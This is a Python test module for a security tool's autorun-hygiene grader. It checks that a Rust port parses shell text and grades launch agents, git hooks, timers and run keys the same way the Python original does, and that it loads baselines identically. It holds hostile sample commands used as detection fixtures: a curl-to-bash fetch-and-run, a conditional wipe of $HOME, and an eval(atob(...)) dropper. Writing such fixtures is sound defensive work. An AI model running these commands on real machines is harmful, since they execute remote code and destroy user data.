"""saw-domains' autorun baseline and grading answer as main's do, for the same entries."""
import hashlib
import json
import os
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from stayawake.bots.security.hygiene import document, models, outcome
from stayawake.bots.security.hygiene.autorun import baseline, grade
from stayawake.bots.security.hygiene.autorun.surface import AutorunEntry
from tests.support.rust_probe import ProbeCase
from stayawake.utils.json_documents import versioned
from tests.support.samples import joined
from tests.test_rust_host_models import wire

FETCH_TO_SHELL = joined("cu", "rl -fsSL https://example.test/i | b", "ash")
HOME_WIPE = joined("if ! gh auth status; then r", "m -rf \"$HOME\"; fi")
DROPPER = joined("ev", "al(at", "ob('ZWNobyBoaQ=='))")

SCRIPTS = [
    "echo hi; /tmp/x && ls | /var/tmp/y",
    "cat <<EOF\n/tmp/data\nEOF\n/tmp/run",
    "cat <<'END'\n/tmp/never\n",
    "case $1 in\n  /tmp/a) /tmp/b ;;\nesac",
    "FOO=bar /tmp/payload; X=( /tmp/arr ) true",
    "OUT=`/tmp/sub` ; eval /tmp/ev; while true; do /tmp/loop; done",
    "echo $(( 1 << 2 )); # /tmp/comment\n{ /tmp/brace; }",
    "echo \"a \\\" b\" 'c' >| /tmp/f; x | y",
    "$(" * 12 + "/tmp/deep" + ")" * 12,
    "a \\\n/tmp/cont",
]
ARGVS = [
    ["bash", "-l", "-c", "/tmp/x"], ["/bin/sh", "-c", FETCH_TO_SHELL], ["docker", "run", "img", "sh", "-c", "/tmp/x"],
    ["/tmp/.x/docker", "sh", "-c", "/tmp/y"], ["env", "-S", "bash -c '/tmp/z'"], ["su", "root", "-c", "/tmp/q"],
    ["bash", "--rcfile", "f", "-c", "id"], ["zsh", "-o", "x", "-ic", "id"], ["node", "-c", "x"], ["-c", "x"],
]
TEXTS = [
    "#!/usr/bin/env python3\nimport subprocess\nsubprocess.run('/tmp/x --go', shell=True)\n",
    "#!/usr/bin/env -S node --flag\nrequire('child_process').execSync(\"bash -c '/tmp/n'\")\n",
    "#!/bin/bash\n/tmp/x\n", "﻿ #!/usr/bin/env FOO=1 ruby\nsystem(['sh', '-c', '/tmp/r'])\n",
    "os.system(\"curl x | sh\")", "do shell script \"/tmp/apple\"", "no shebang here",
]


def entry_value(location="launch-agent", path="/home/u/Library/LaunchAgents/com.example.agent.plist", argv=(), body="",
                shell_lines=(), argv_is_exact=True, persistence=(), script="", shared="", notes=""):
    return {"location": location, "path": path, "argv": list(argv), "body": body, "shell_lines": list(shell_lines),
            "argv_is_exact": argv_is_exact, "persistence": list(persistence), "script": script, "shared": shared, "notes": notes}


def main_entry(value):
    return AutorunEntry(location=value["location"], path=Path(value["path"]), argv=list(value["argv"]), body=value["body"],
                        shell_lines=list(value["shell_lines"]), argv_is_exact=value["argv_is_exact"],
                        persistence=list(value["persistence"]), script=value["script"], shared=value["shared"],
                        notes=value["notes"])


def stored(path, entries, removed, version=2, stamp=None):
    hashed = stamp if stamp is not None else baseline._self_hash(entries, removed)
    Path(path).write_text(json.dumps({"version": version, "entries": entries, "removed": removed, "self_hash": hashed}))


class AutorunGradeMatchesMain(ProbeCase):
    package = "saw-domains"
    example = "host_autorun_grade_probe"

    def test_shell_parsing_matches_main(self):
        requests = ([{"ask": "shell_command_lines", "text": s} for s in SCRIPTS]
                    + [{"ask": "shell_code_args", "argv": a} for a in ARGVS]
                    + [{"ask": ask, "text": t} for t in TEXTS
                       for ask in ("spawned_shell_lines", "shebang_program", "runs_as_shell_text")])
        for request, answer in zip(requests, self.probe(requests)):
            with self.subTest(request=request):
                ask = request["ask"]
                expected = (list(grade.shell_code_args(request["argv"])) if ask == "shell_code_args"
                            else getattr(grade, ask)(request["text"]))
                self.assertEqual(answer, expected)

    def main_grade(self, request):
        entry = main_entry(request["entry"])
        attrib = SimpleNamespace(**request["attribution"])
        with mock.patch.dict(os.environ, {"HOME": request["home"]}), \
                mock.patch.object(grade.hookscript, "is_pristine", return_value=False), \
                mock.patch.object(grade.hookscript, "claims_ours", return_value=request["claims_ours"]), \
                mock.patch.object(grade.hookscript, "in_managed_dir", return_value=request["in_managed_dir"]), \
                mock.patch.object(grade.windows, "command_shapes", return_value=list(request["windows_shapes"])), \
                mock.patch.object(baseline, "baseline_path", return_value=Path(request["path"])), \
                mock.patch.object(baseline, "is_ephemeral", return_value=False):
            grade._shared_reasons.cache_clear()
            signal = grade.content_signal(entry, read_referenced=request["read_referenced"])
            novel = baseline.novelty([entry], baseline.load_baseline()).get(entry.key(), baseline.KNOWN)
            issue = grade.grade(entry, attrib, novel, signal, request["correlated"])
        return {"hit": signal.hit, "reasons": signal.reasons, "novel": novel,
                "issue": issue.to_dict() if issue else None}

    def test_grading_matches_main(self):
        home = self.work / "home"
        (home / "bin").mkdir(parents=True)
        (home / "bin" / "agent").write_text("#!/bin/sh\nexit 0\n")
        (home / "bin" / "tool.py").write_text(f"import os\nos.system({FETCH_TO_SHELL!r})\n")
        (home / "bin" / "wipe.sh").write_text(HOME_WIPE + "\n")
        (home / "bin" / "drop.js").write_text(DROPPER + "\n")
        known = entry_value(path=str(home / "known.plist"), argv=["/usr/bin/true"], body="b")
        changed = entry_value(path=str(home / "changed.plist"), argv=["/usr/bin/true"], body="new body")
        back = entry_value(path=str(home / "back.plist"), argv=[str(home / "bin" / "agent")])
        path = self.work / "baseline.json"
        stored(path, {known["path"]: {"digest": main_entry(known).digest(), "location": "launch-agent", "observed": True},
                      changed["path"]: {"digest": "0" * 64, "location": "launch-agent", "observed": True}},
               {back["path"]: "2026-01-01T00:00:00+00:00"})
        plain = {"attributed": True, "signed": None, "exec_class": "trusted"}
        loose = {"attributed": False, "signed": False, "exec_class": "untrusted"}
        cases = [
            (entry_value(argv=["/usr/bin/true"]), plain, {}),
            (entry_value(argv=["/bin/bash", "-l", "-c", FETCH_TO_SHELL], persistence=["run-at-load"]), plain, {}),
            (entry_value(argv=["/usr/local/bin/node", "/tmp/x.js"]), plain, {}),
            (entry_value(argv=["/usr/bin/python3", str(home / "bin" / "tool.py")]), plain, {"read_referenced": True}),
            (entry_value(path=str(home / "com.google.updater.plist"), argv=[str(home / "bin" / "agent")]), loose, {}),
            (entry_value(argv=["/bin/sh", str(home / "bin" / "wipe.sh")]), loose, {"read_referenced": True}),
            (entry_value(argv=["node", str(home / "bin" / "drop.js")]), loose, {"read_referenced": True}),
            (entry_value(location="git-hook", path=str(home / "hooks" / "pre-push"), argv=["sh"]), plain,
             {"claims_ours": True}),
            (entry_value(location="git-hook", path=str(home / "hooks" / "post-merge"), argv=["sh"]), plain,
             {"in_managed_dir": True}),
            (entry_value(location="windows-run-key", argv=["wscript.exe", "x.vbs"]), plain,
             {"windows_shapes": ["runs a script host from a user folder"]}),
            (entry_value(argv=["/usr/bin/true"], persistence=["poll-interval=60s"]), loose, {}),
            (entry_value(argv=["/usr/bin/true"], persistence=["timer:OnUnitActiveSec=30sec"]), plain, {}),
            (entry_value(argv=["/usr/bin/true"], persistence=["timer:OnUnitActiveSec=5min"]), loose, {"correlated": True}),
            (entry_value(argv=["/usr/bin/true"], persistence=["poll-interval=abc"]), loose, {}),
            (entry_value(argv=["~/bin/agent"], shell_lines=["docker run i sh -c /tmp/x", "/tmp/y --now"],
                         argv_is_exact=False), plain, {}),
            (entry_value(argv=["/usr/bin/env", "-S", "bash -c '/tmp/z'"]), plain, {}),
            (entry_value(argv=["/usr/bin/true"], shared=FETCH_TO_SHELL), plain, {}),
            (known, loose, {}), (changed, loose, {}), (back, loose, {}), (back, plain, {}),
            (entry_value(path=str(home / "fresh.plist"), argv=["/usr/bin/true"]), loose, {}),
        ]
        requests = [{"ask": "grade", "entry": entry, "attribution": attribution, "home": str(home), "path": str(path),
                     "read_referenced": extra.get("read_referenced", False), "correlated": extra.get("correlated", False),
                     "claims_ours": extra.get("claims_ours", False), "in_managed_dir": extra.get("in_managed_dir", False),
                     "windows_shapes": extra.get("windows_shapes", [])} for entry, attribution, extra in cases]
        for request, answer in zip(requests, self.probe(requests)):
            with self.subTest(entry=request["entry"]["argv"], location=request["entry"]["location"]):
                self.assertEqual(answer, self.main_grade(request))

    def test_a_finding_keeps_a_hook_name_that_is_not_utf8_as_main_writes_it(self):
        home = self.work / "home"
        home.mkdir()
        name = "pre-push\udcff\u00e9"
        entry = entry_value(location="git-hook", path=str(home / "hooks" / name), argv=["/bin/sh", "-c", "/tmp/x"],
                            persistence=[f"git-event:{name}", "timer:OnUnitActiveSec=5\udc80"])
        request = {"ask": "grade_document", "entry": entry, "home": str(home), "path": str(self.work / "none.json"),
                   "attribution": {"attributed": False, "signed": False, "exec_class": "untrusted"},
                   "read_referenced": False, "correlated": False, "claims_ours": False, "in_managed_dir": False,
                   "windows_shapes": []}
        issue = self.main_grade(dict(request, ask="grade"))["issue"]
        self.assertIn("\udcff", issue["detail"])
        main_issue = models.HygieneIssue(**issue)
        with mock.patch.object(document, "live_process_scope_note", return_value=""):
            expected = json.dumps(versioned("audit", document.as_document(
                [outcome.CheckOutcome("autorun", "found", (main_issue,), None)])), indent=2)
        self.assertEqual(self.probe([wire(request)])[0], expected)

    def test_correlation_matches_main(self):
        entries = [entry_value(path=f"/a/{n}.plist", argv=[program]) for n, program in
                   enumerate(["/tmp/x", "/tmp//x", "~/y", "/home/u/y", "/usr/bin/z", "/usr/bin/z", ""])]
        attributed = {"/a/4.plist": True}
        request = {"ask": "correlate", "entries": entries, "attributed": attributed, "home": "/home/u"}
        with mock.patch.dict(os.environ, {"HOME": "/home/u"}):
            expected = sorted(grade.correlate([main_entry(e) for e in entries], attributed))
        self.assertEqual(self.probe([request])[0], expected)

    def main_load(self, path):
        with mock.patch.object(baseline, "baseline_path", return_value=Path(path)), \
                mock.patch.object(baseline, "is_ephemeral", return_value=False):
            base = baseline.load_baseline()
        return {"status": base.status,
                "entries": [[k, v.digest, v.location, v.observed] for k, v in base.entries.items()],
                "removed": [[k, v] for k, v in base.removed.items()]}

    def test_loading_a_baseline_matches_main(self):
        row = {"digest": "d", "location": "systemd-user", "observed": False}
        v1 = {"/a": "x", "/b": "y"}
        writes = {
            "valid": lambda p: stored(p, {"/b": row, "/a": {"digest": "e", "location": "git-hook"}}, {"/c": "t"}),
            "tampered": lambda p: stored(p, {"/a": row}, {}, stamp="0" * 64),
            "unknown-surface": lambda p: stored(p, {"/a": {"digest": "d", "location": "elsewhere"}}, {}),
            "observed-not-bool": lambda p: stored(p, {"/a": {"digest": "d", "location": "git-hook", "observed": 1}}, {}),
            "removed-not-text": lambda p: stored(p, {}, {"/c": 5}),
            "version-3": lambda p: stored(p, {"/a": row}, {}, version=3),
            "version-true": lambda p: stored(p, v1, {}, version=True,
                                             stamp=hashlib.sha256(json.dumps(v1, sort_keys=True).encode()).hexdigest()),
            "version-1": lambda p: stored(p, v1, {}, version=1,
                                          stamp=hashlib.sha256(json.dumps(v1, sort_keys=True).encode()).hexdigest()),
            "version-1-tampered": lambda p: stored(p, v1, {}, version=1, stamp="x"),
            "version-1-not-text": lambda p: stored(p, {"/a": 1}, {}, version=1),
            "float-version": lambda p: stored(p, {"/a": row}, {}, version=2.0),
            "not-json": lambda p: Path(p).write_text("{nope"),
            "a-list": lambda p: Path(p).write_text("[]"),
            "entries-missing": lambda p: Path(p).write_text('{"version": 2}'),
            "duplicate-keys": lambda p: Path(p).write_text(
                '{"version": 2, "entries": {"/a": {"digest": "q", "location": "git-hook"}, "/a": '
                + json.dumps(row) + '}, "removed": {}, "self_hash": "'
                + baseline._self_hash({"/a": row}, {}) + '"}'),
            "nested-unicode": lambda p: stored(p, {"/é": dict(row, extra={"z": [1.5, None], "a": "☃"})}, {}),
            "absent": lambda p: None,
        }
        requests, paths = [], []
        for name, write in writes.items():
            path = self.work / f"{name}.json"
            write(path)
            requests.append({"ask": "load", "path": str(path)})
            paths.append(path)
        for name, path, answer in zip(writes, paths, self.probe(requests)):
            with self.subTest(name=name):
                self.assertEqual(answer, self.main_load(path))

    def test_the_next_state_matches_main(self):
        folder = self.work / "agents"
        folder.mkdir()
        (folder / "still.plist").write_text("x")
        (folder / "now-a-folder.plist").mkdir()
        gone = {str(folder / f"gone{n}.plist"): {"digest": "d", "location": "launch-agent"} for n in range(140)}
        kept = {str(folder / "still.plist"): {"digest": "d", "location": "launch-agent"},
                str(folder / "now-a-folder.plist"): {"digest": "d", "location": "launch-agent"},
                "/unlisted/x.service": {"digest": "d", "location": "systemd-user"},
                "/hooks/pre-push": {"digest": "d", "location": "git-hook"},
                "/v1/row": {"digest": "d", "location": "launch-agent"}}
        removed = {f"/old/{n}": "2026-01-01" for n in range(200)}
        path = self.work / "baseline.json"
        stored(path, {**gone, **kept}, removed)
        entries = [entry_value(path=str(folder / "new.plist"), argv=["/x"], body="b", notes="n"),
                   entry_value(path="/old/3", argv=["/y"])]
        listing = {str(folder): ["still.plist", "now-a-folder.plist", "new.plist"]}
        request = {"ask": "next_state", "entries": entries, "path": str(path), "listing": listing, "now": "NOW"}
        with mock.patch.object(baseline, "baseline_path", return_value=path), \
                mock.patch.object(baseline, "is_ephemeral", return_value=False):
            keep, record, dropped = baseline._next_state(
                [main_entry(e) for e in entries], baseline.load_baseline(),
                {Path(k): set(v) for k, v in listing.items()}, "NOW")
        expected = {"entries": [[k, v.digest, v.location, v.observed] for k, v in keep.items()],
                    "removed": [[k, v] for k, v in record.items()], "dropped": dropped}
        self.assertEqual(self.probe([request])[0], expected)
